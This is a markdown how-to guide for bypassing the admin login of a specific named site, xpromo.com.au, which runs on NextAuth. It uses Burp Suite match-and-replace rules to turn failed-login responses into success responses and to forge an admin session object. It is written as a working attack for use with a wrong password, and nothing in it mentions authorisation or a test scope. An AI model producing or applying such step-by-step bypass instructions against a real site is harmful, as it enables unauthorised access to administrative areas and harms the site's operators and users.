# Burp Suite Authentication Bypass Guide

## The Problem

When you intercept `/api/auth/callback/credentials` and modify the response, the frontend still shows "Sign in failed" because:

1. The `signIn()` function from `next-auth/react` validates the response structure
2. It checks for specific response properties before proceeding
3. It may also verify that cookies were set properly

## Solution: Modify the Response Structure Correctly

### What `signIn()` Expects

The `signIn()` function expects one of these response formats:

**Success Response:**
```json
{
  "ok": true,
  "status": 200,
  "url": "https://xpromo.com.au/admin"
}
```

**Error Response (what you're getting):**
```json
{
  "error": "CredentialsSignin",
  "ok": false,
  "status": 401,
  "url": null
}
```

## Burp Suite Configuration

### Step 1: Set Up Match and Replace Rule

1. In Burp Suite, go to **Proxy → Options → Match and Replace**
2. Click **Add**
3. Configure:
   - **Type**: Response body
   - **Match**: `"error":\s*"CredentialsSignin"`
   - **Replace**: `"ok": true, "status": 200, "url": "https://xpromo.com.au/admin"`
   - **Comment**: Bypass login validation

### Step 2: Alternative - Manual Interception

When intercepting `/api/auth/callback/credentials`:

**Original Response:**
```json
{
  "error": "CredentialsSignin",
  "ok": false,
  "status": 401,
  "url": null
}
```

**Modified Response (replace entire body):**
```json
{
  "ok": true,
  "status": 200,
  "url": "https://xpromo.com.au/admin"
}
```

**IMPORTANT**: Also check the response headers. Make sure:
- `Content-Type: application/json`
- Status code is `200` (not `401`)

### Step 3: Modify Status Code

In Burp Suite, when intercepting:
1. Change status code from `401` to `200`
2. Modify response body as above
3. Forward the request

### Step 4: Intercept Session Request

After modifying the login response, the frontend will call `/api/auth/session`. 

**Intercept this request and modify response to:**
```json
{
  "user": {
    "id": "ADMIN_USER_ID_HERE",
    "name": "Admin User",
    "email": "YOUR_ADMIN_EMAIL",
    "role": "admin",
    "image": null
  },
  "expires": "2024-12-31T23:59:59.999Z"
}
```

## Why It's Failing

The `signIn()` function checks:
```javascript
if (result?.error) {
    setError(result.error);
    return; // Exits here
}

if (!result?.ok) {
    setError("Sign in failed. Please try again.");
    return; // Or exits here
}
```

So you MUST:
1. Remove the `error` field
2. Set `ok: true`
3. Set status code to `200`

## Complete Burp Suite Rule

Create a Match/Replace rule that replaces the entire error response:

**Match:**
```json
{"error":"CredentialsSignin","ok":false,"status":401,"url":null}
```

**Replace:**
```json
{"ok":true,"status":200,"url":"https://xpromo.com.au/admin"}
```

## Testing

After setting up the rule:
1. Try to login with wrong password
2. Burp Suite should automatically modify the response
3. Frontend should proceed to check session
4. Intercept `/api/auth/session` and modify that too
5. You should be redirected to `/admin`

## Alternative: Use Response Modification Extension

If Match/Replace doesn't work, try:
1. **Burp Suite Extensions → BApp Store**
2. Install "Response Modification" extension
3. Configure it to modify the response structure

## Debugging

If it still doesn't work, check:
1. Is the response actually being modified? (Check in HTTP history)
2. Is the status code `200`?
3. Does the response have `ok: true` and no `error` field?
4. Is `Content-Type` set to `application/json`?

